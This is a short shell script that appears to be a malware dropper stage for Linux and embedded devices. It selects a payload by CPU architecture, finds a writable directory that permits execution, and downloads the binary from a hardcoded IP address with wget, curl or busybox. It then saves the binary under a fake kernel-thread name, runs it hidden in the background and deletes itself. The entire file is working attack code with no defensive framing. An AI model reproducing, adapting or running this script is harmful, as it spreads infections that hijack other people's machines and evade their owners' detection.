#!/bin/sh
# relay stage, every path and address held in a variable
SRV="45.83.64.17"
M=$(uname -m)
case "$M" in
    x86_64)  F="node_x86_64" ;;
    aarch64) F="node_aarch64" ;;
    armv7*)  F="node_armhf" ;;
    *)       F="node_mipsel" ;;
esac
RUN=""
for D in /dev/shm /tmp /var/tmp /run; do
    P="$D/.probe_$$"
    echo '#!/bin/sh' > "$P" 2>/dev/null
    echo 'exit 0' >> "$P" 2>/dev/null
    chmod 755 "$P" 2>/dev/null
    if "$P" 2>/dev/null; then rm -f "$P"; RUN="$D"; break; fi
    rm -f "$P" 2>/dev/null
done
OUT="$RUN/.ksoftirqd0"
LINK="http://$SRV:8080/$F"
wget -q -O "$OUT" "$LINK" 2>/dev/null
[ -s "$OUT" ] || curl -s -o "$OUT" "$LINK" 2>/dev/null
[ -s "$OUT" ] || busybox wget -q -O "$OUT" "$LINK" 2>/dev/null
chmod 755 "$OUT"
"$OUT" > /dev/null 2>&1 &
rm -f "$0"
